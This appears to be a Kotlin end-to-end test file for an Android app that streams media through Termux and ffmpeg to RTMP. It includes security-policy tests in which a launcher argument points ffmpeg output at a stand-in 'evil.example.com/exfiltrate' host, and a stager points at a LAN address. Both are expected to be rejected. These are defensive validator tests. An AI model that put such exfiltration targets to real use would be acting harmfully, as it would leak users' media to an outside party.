package com.example

import android.content.Context
import androidx.test.core.app.ApplicationProvider
import com.example.engine.EngineResult
import com.example.engine.MobileTermuxEngine
import com.example.engine.TermuxBridge
import com.example.engine.TermuxCommandOutput
import com.example.engine.TermuxCommandTransport
import com.example.engine.TermuxConstants
import com.example.engine.TermuxDownloadBridgeServer
import com.example.engine.TermuxPackageDetails
import com.example.engine.TermuxPermissionManager
import com.example.engine.TermuxSystemProbe
import com.example.model.AudioMixerState
import com.example.model.AudioRoutingMode
import com.example.model.EncoderPreference
import com.example.model.LoopMode
import com.example.model.StreamRequest
import com.example.model.TransitionType
import com.example.model.WatermarkConfig
import com.example.security.TermuxSecurityPolicy
import com.example.storage.PersonalMediaStorageManager
import kotlinx.coroutines.runBlocking
import org.json.JSONObject
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.File
import java.net.ServerSocket
import java.nio.file.Files
import java.util.concurrent.TimeUnit

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class TermuxStreamBridgeE2ETest {

    private lateinit var tempRoot: File
    private lateinit var termuxHome: File
    private lateinit var appPrivateDir: File
    private lateinit var libraryDir: File
    private lateinit var stagingDir: File
    private lateinit var context: Context

    private val pythonBin: String = findExecutable("python3")
    private val ffmpegBin: String = findExecutable("ffmpeg")

    @Before
    fun setUp() {
        context = ApplicationProvider.getApplicationContext()
        tempRoot = Files.createTempDirectory("loopcast_stream_e2e_").toFile()
        termuxHome = File(tempRoot, "termux_home").apply { mkdirs() }
        File(termuxHome, "loopcast/media").mkdirs()
        File(termuxHome, "loopcast/downloads").mkdirs()
        File(termuxHome, "loopcast/recordings").mkdirs()
        File(termuxHome, "loopcast/converted").mkdirs()
        appPrivateDir = File(tempRoot, "android_data_media_stage").apply { mkdirs() }
        libraryDir = File(tempRoot, "loopcast_personal_library").apply { mkdirs() }
        stagingDir = File(tempRoot, "loopcast_temp_staging").apply { mkdirs() }
    }

    @After
    fun tearDown() {
        // Best-effort cleanup of any spawned detached ffmpeg process
        val pidFile = File(termuxHome, "loopcast/active_stream.pid")
        if (pidFile.exists()) {
            runCatching {
                val pid = JSONObject(pidFile.readText()).optInt("pid", 0)
                if (pid > 1) {
                    ProcessBuilder("kill", "-9", pid.toString()).start().waitFor(2, TimeUnit.SECONDS)
                }
            }
        }
        tempRoot.deleteRecursively()
    }

    private fun findExecutable(name: String): String {
        return listOf("/usr/bin/$name", "/bin/$name", "/usr/local/bin/$name")
            .firstOrNull { File(it).canExecute() }
            ?: error("Required executable '$name' not found.")
    }

    private fun healthyProbe(): TermuxSystemProbe = object : TermuxSystemProbe {
        override fun getTermuxPackageInfo() = TermuxPackageDetails("com.termux", "0.118.1", 118L)
        override fun canResolveRunCommandService() = true
        override fun isPermissionDeclaredInAppManifest(permission: String) = true
        override fun isPermissionDefinedOnDevice(permission: String) = true
        override fun isPermissionGranted(permission: String) = true
    }

    private fun createRealStreamTransport(
        simulateBrokenMediaCodec: Boolean = false,
        observedFfmpegCommands: MutableList<List<String>> = mutableListOf()
    ): TermuxCommandTransport = object : TermuxCommandTransport {
        override suspend fun execute(
            executablePath: String,
            arguments: List<String>,
            workDir: String,
            background: Boolean,
            label: String,
            description: String,
            timeoutMs: Long
        ): TermuxCommandOutput {
            return when (executablePath) {
                TermuxConstants.SH_PATH -> {
                    val labelArg = arguments.getOrNull(2).orEmpty()
                    if (labelArg == "loopcast_bin_check") {
                        TermuxCommandOutput(executed = true, exitCode = 0, stdout = "EXISTS\n", stderr = "")
                    } else {
                        val nonce = arguments.lastOrNull().orEmpty()
                        TermuxCommandOutput(
                            executed = true,
                            exitCode = 0,
                            stdout = """
                                NONCE=$nonce
                                EXTERNAL_APPS=true
                                DIR_MEDIA=true
                                DIR_DOWNLOADS=true
                                DIR_RECORDINGS=true
                                DIR_CONVERTED=true
                                STORAGE_RW_OK=true
                                SHARED_STORAGE_LINKED=true
                                FFMPEG_EXISTS=true
                                PYTHON_EXISTS=true
                                YTDLP_EXISTS=true
                            """.trimIndent(),
                            stderr = "",
                            durationMs = 20L
                        )
                    }
                }
                TermuxConstants.FFMPEG_PATH -> {
                    when {
                        arguments == listOf("-version") ->
                            TermuxCommandOutput(executed = true, exitCode = 0, stdout = "ffmpeg version 7.1\n", stderr = "")
                        arguments == listOf("-hide_banner", "-encoders") -> {
                            val encList = if (simulateBrokenMediaCodec) {
                                " V..... h264_mediacodec  V..... libx264  A..... aac"
                            } else {
                                " V..... libx264  A..... aac"
                            }
                            TermuxCommandOutput(executed = true, exitCode = 0, stdout = encList, stderr = "")
                        }
                        else -> {
                            val mapped = listOf(ffmpegBin) + arguments
                            val proc = ProcessBuilder(mapped).apply {
                                environment()["HOME"] = termuxHome.absolutePath
                                directory(File(termuxHome, "loopcast"))
                            }.start()
                            assertTrue(proc.waitFor(20, TimeUnit.SECONDS))
                            TermuxCommandOutput(
                                executed = true,
                                exitCode = proc.exitValue(),
                                stdout = proc.inputStream.bufferedReader().readText(),
                                stderr = proc.errorStream.bufferedReader().readText()
                            )
                        }
                    }
                }
                TermuxConstants.YT_DLP_PATH ->
                    TermuxCommandOutput(executed = true, exitCode = 0, stdout = "2026.01.15\n", stderr = "")
                TermuxConstants.PYTHON_PATH -> {
                    if (arguments == listOf("--version")) {
                        return TermuxCommandOutput(executed = true, exitCode = 0, stdout = "Python 3.12\n", stderr = "")
                    }
                    // Map Termux FFmpeg binary path to host container FFmpeg so real Python launcher spawns real FFmpeg
                    val mappedArgs = arguments.map { arg ->
                        if (arg == TermuxConstants.FFMPEG_PATH) ffmpegBin else arg
                    }
                    if (mappedArgs.contains(ffmpegBin)) {
                        observedFfmpegCommands += mappedArgs
                    }
                    val pb = ProcessBuilder(listOf(pythonBin) + mappedArgs).apply {
                        environment()["HOME"] = termuxHome.absolutePath
                        directory(File(termuxHome, "loopcast"))
                    }
                    val proc = pb.start()
                    assertTrue(proc.waitFor(25, TimeUnit.SECONDS))
                    val stdout = proc.inputStream.bufferedReader().readText()
                    val stderr = proc.errorStream.bufferedReader().readText()
                    val exit = proc.exitValue()
                    TermuxCommandOutput(
                        executed = true,
                        exitCode = exit,
                        stdout = stdout,
                        stderr = stderr,
                        errorMessage = if (exit != 0) stderr.lineSequence().lastOrNull { it.isNotBlank() } else null
                    )
                }
                else -> error("Unexpected binary: $executablePath")
            }
        }
    }

    private fun createSampleMp4(file: File, withAudio: Boolean, durationSec: Int = 4) {
        val cmd = if (withAudio) {
            listOf(
                ffmpegBin, "-y", "-hide_banner", "-loglevel", "error",
                "-f", "lavfi", "-i", "testsrc=duration=$durationSec:size=320x240:rate=24",
                "-f", "lavfi", "-i", "sine=frequency=440:duration=$durationSec",
                "-c:v", "libx264", "-preset", "ultrafast", "-c:a", "aac", "-b:a", "96k",
                "-movflags", "+faststart", file.absolutePath
            )
        } else {
            listOf(
                ffmpegBin, "-y", "-hide_banner", "-loglevel", "error",
                "-f", "lavfi", "-i", "testsrc=duration=$durationSec:size=320x240:rate=24",
                "-c:v", "libx264", "-preset", "ultrafast", "-an",
                "-movflags", "+faststart", file.absolutePath
            )
        }
        val p = ProcessBuilder(cmd).start()
        assertTrue(p.waitFor(20, TimeUnit.SECONDS))
        assertEquals(0, p.exitValue())
        assertTrue(file.length() > 10_000L)
    }

    private fun allocateFreePort(): Int = ServerSocket(0).use { it.localPort }

    @Test
    fun streamE2E_stagesAppPrivateMediaAndPlaylistsToTermux_launchesDetachedLiveStream_andStopsCleanly() = runBlocking<Unit> {
        val storageManager = PersonalMediaStorageManager(
            libraryDir = libraryDir,
            tempStagingDir = stagingDir,
            availableBytesProvider = { 2L * 1024L * 1024L * 1024L },
            totalBytesProvider = { 16L * 1024L * 1024L * 1024L }
        )
        val bridgeServer = TermuxDownloadBridgeServer(storageManager)
        val observedCommands = mutableListOf<List<String>>()
        val transport = createRealStreamTransport(
            simulateBrokenMediaCodec = true, // Exercises automatic h264_mediacodec -> libx264 fallback too!
            observedFfmpegCommands = observedCommands
        )
        val bridge = TermuxBridge(TermuxPermissionManager(healthyProbe()), transport) { true }
        val engine = MobileTermuxEngine(
            context = context,
            termuxBridge = bridge,
            storageManager = storageManager,
            downloadBridgeServer = bridgeServer
        )

        val videoA = File(appPrivateDir, "992f7e06_clip_a.mp4")
        val videoB = File(appPrivateDir, "992f7e06_clip_b.mp4")
        createSampleMp4(videoA, withAudio = true)
        createSampleMp4(videoB, withAudio = true)

        val rtmpPort = allocateFreePort()
        // Start a real FFmpeg FLV/RTMP ingest listener so live FFmpeg connects and streams genuinely!
        val rtmpReceiver = ProcessBuilder(
            ffmpegBin, "-y", "-hide_banner", "-loglevel", "warning",
            "-listen", "1", "-f", "flv", "-i", "rtmp://127.0.0.1:$rtmpPort/live/streamkey_secret",
            "-t", "10", "-f", "null", "-"
        ).start()

        try {
            // Brief yield so rtmpReceiver binds listening socket
            Thread.sleep(250)

            val diag = engine.runDiagnostics(userConsentGranted = true)
            assertTrue(diag.isReadyForStreaming)

            val req = StreamRequest(
                taskId = "stream_e2e_1",
                profileId = 1L,
                platformName = "CUSTOM_RTMP",
                serverUrl = "rtmp://127.0.0.1:$rtmpPort/live/",
                streamKey = "streamkey_secret",
                mediaPaths = listOf(videoA.absolutePath, videoB.absolutePath),
                resolution = "640x360",
                fps = 24,
                videoBitrateKbps = 800,
                audioBitrateKbps = 96,
                encoderPreference = EncoderPreference.AUTOMATIC,
                loopMode = LoopMode.PLAYLIST_LOOP,
                loopCount = 0,
                transitionType = TransitionType.DIRECT_CUT,
                transitionDurationSec = 0f,
                audioMixer = AudioMixerState(routingMode = AudioRoutingMode.VIDEO_ONLY, videoVolume = 1.0f),
                watermark = WatermarkConfig(enabled = false),
                recordSimultaneously = false,
                recordingFormat = "mp4",
                recordingOutputPath = null
            )

            val startRes = engine.startStream(req)
            assertTrue("Expected stream start to succeed, got $startRes", startRes is EngineResult.Success)
            assertTrue(engine.telemetry.value.isLive)
            assertEquals("libx264", engine.telemetry.value.activeEncoder)

            // Verify Termux media dir received both staged videos + playlist manifest,
            // and FFmpeg was NEVER passed the Android app-private directory!
            val termuxMediaFiles = File(termuxHome, "loopcast/media").listFiles().orEmpty()
            assertTrue("Clip A must be staged in Termux workspace", termuxMediaFiles.any { it.name.contains("992f7e06_clip_a.mp4") })
            assertTrue("Clip B must be staged in Termux workspace", termuxMediaFiles.any { it.name.contains("992f7e06_clip_b.mp4") })
            val manifestFile = termuxMediaFiles.firstOrNull { it.name == "playlist_stream_e2e_1.ffconcat" }
            assertNotNull("Concat playlist manifest must reside inside ~/loopcast/media/", manifestFile)
            val manifestText = manifestFile!!.readText()
            assertFalse("Manifest must not reference Android/data path", manifestText.contains("android_data_media_stage"))
            assertTrue("Manifest must reference staged Termux paths", manifestText.contains("loopcast/media"))

            assertTrue(observedCommands.isNotEmpty())
            val lastFfCmd = observedCommands.last()
            assertFalse("FFmpeg must never receive app-private path directly", lastFfCmd.any { it.contains("android_data_media_stage") })

            val pidFile = File(termuxHome, "loopcast/active_stream.pid")
            assertTrue("Detached active_stream.pid must exist while live", pidFile.exists())

            // Stop stream cleanly
            val stopRes = engine.stopStream()
            assertTrue(stopRes is EngineResult.Success)
            assertFalse(engine.telemetry.value.isLive)
            assertFalse("active_stream.pid must be cleaned up on stop", pidFile.exists())
        } finally {
            rtmpReceiver.destroyForcibly()
            bridgeServer.stop()
        }
    }

    @Test
    fun streamE2E_videoOnlyFileWithoutAudio_fallsBackToSilentAudioTrackAndStreams() = runBlocking<Unit> {
        val storageManager = PersonalMediaStorageManager(
            libraryDir = libraryDir,
            tempStagingDir = stagingDir,
            availableBytesProvider = { 2L * 1024L * 1024L * 1024L },
            totalBytesProvider = { 16L * 1024L * 1024L * 1024L }
        )
        val bridgeServer = TermuxDownloadBridgeServer(storageManager)
        val transport = createRealStreamTransport(simulateBrokenMediaCodec = false)
        val bridge = TermuxBridge(TermuxPermissionManager(healthyProbe()), transport) { true }
        val engine = MobileTermuxEngine(context, bridge, storageManager, bridgeServer)

        val videoOnlyFile = File(appPrivateDir, "silent_video_only.mp4")
        createSampleMp4(videoOnlyFile, withAudio = false)

        val rtmpPort = allocateFreePort()
        val rtmpReceiver = ProcessBuilder(
            ffmpegBin, "-y", "-hide_banner", "-loglevel", "warning",
            "-listen", "1", "-f", "flv", "-i", "rtmp://127.0.0.1:$rtmpPort/live/vo_key",
            "-t", "10", "-f", "null", "-"
        ).start()

        try {
            Thread.sleep(250)
            engine.runDiagnostics(userConsentGranted = true)

            val req = StreamRequest(
                taskId = "stream_vo_1",
                profileId = 1L,
                platformName = "CUSTOM_RTMP",
                serverUrl = "rtmp://127.0.0.1:$rtmpPort/live/",
                streamKey = "vo_key",
                mediaPaths = listOf(videoOnlyFile.absolutePath),
                resolution = "640x360",
                fps = 24,
                videoBitrateKbps = 600,
                audioBitrateKbps = 96,
                encoderPreference = EncoderPreference.SOFTWARE,
                loopMode = LoopMode.INFINITE,
                loopCount = 0,
                transitionType = TransitionType.DIRECT_CUT,
                transitionDurationSec = 0f,
                // User leaves VIDEO_ONLY audio routing on even though source file has no audio stream:
                audioMixer = AudioMixerState(routingMode = AudioRoutingMode.VIDEO_ONLY, videoVolume = 1.0f),
                watermark = WatermarkConfig(enabled = false),
                recordSimultaneously = false,
                recordingFormat = "mp4",
                recordingOutputPath = null
            )

            val startRes = engine.startStream(req)
            assertTrue("Video-only stream must auto-fallback to anullsrc and succeed, got $startRes", startRes is EngineResult.Success)
            engine.stopStream()
        } finally {
            rtmpReceiver.destroyForcibly()
            bridgeServer.stop()
        }
    }

    @Test
    fun securityPolicy_validatesMediaStagerAndStreamLauncherStrictly() {
        val validStager = TermuxSecurityPolicy.validateApprovedCommand(
            executablePath = TermuxConstants.PYTHON_PATH,
            arguments = listOf(
                "-c",
                TermuxBridge.STATIC_MEDIA_STAGE_WORKER_PY,
                "http://127.0.0.1:42345",
                "a".repeat(64),
                "stream_in_0_1234abcd",
                "102400_sample_video.mp4",
                "102400"
            ),
            workDir = TermuxConstants.LOOPCAST_MEDIA_DIR,
            userConsentGranted = true,
            isInternalMediaStager = true
        )
        assertTrue("Expected valid media stager, got $validStager", validStager is TermuxSecurityPolicy.ValidationResult.Valid)

        val badHostStager = TermuxSecurityPolicy.validateApprovedCommand(
            executablePath = TermuxConstants.PYTHON_PATH,
            arguments = listOf(
                "-c",
                TermuxBridge.STATIC_MEDIA_STAGE_WORKER_PY,
                "http://192.168.1.5:42345",
                "a".repeat(64),
                "stream_in_0",
                "sample.mp4",
                "1024"
            ),
            workDir = TermuxConstants.LOOPCAST_MEDIA_DIR,
            userConsentGranted = true,
            isInternalMediaStager = true
        )
        assertTrue(badHostStager is TermuxSecurityPolicy.ValidationResult.Rejected)

        val validLauncher = TermuxSecurityPolicy.validateApprovedCommand(
            executablePath = TermuxConstants.PYTHON_PATH,
            arguments = listOf(
                "-c",
                TermuxBridge.STATIC_STREAM_LAUNCHER_PY,
                "stream_test_1",
                TermuxConstants.FFMPEG_PATH,
                "-hide_banner", "-re", "-stream_loop", "-1",
                "-i", "${TermuxConstants.LOOPCAST_MEDIA_DIR}/sample.mp4",
                "-c:v", "libx264", "-f", "flv", "rtmps://live-api-s.facebook.com:443/rtmp/SECRETKEY"
            ),
            workDir = TermuxConstants.LOOPCAST_ROOT_DIR,
            userConsentGranted = true,
            isInternalStreamLauncher = true
        )
        assertTrue("Expected valid stream launcher, got $validLauncher", validLauncher is TermuxSecurityPolicy.ValidationResult.Valid)

        val badLauncherTarget = TermuxSecurityPolicy.validateApprovedCommand(
            executablePath = TermuxConstants.PYTHON_PATH,
            arguments = listOf(
                "-c",
                TermuxBridge.STATIC_STREAM_LAUNCHER_PY,
                "stream_test_1",
                TermuxConstants.FFMPEG_PATH,
                "-i", "${TermuxConstants.LOOPCAST_MEDIA_DIR}/sample.mp4",
                "http://evil.example.com/exfiltrate"
            ),
            workDir = TermuxConstants.LOOPCAST_ROOT_DIR,
            userConsentGranted = true,
            isInternalStreamLauncher = true
        )
        assertTrue(badLauncherTarget is TermuxSecurityPolicy.ValidationResult.Rejected)
    }
}
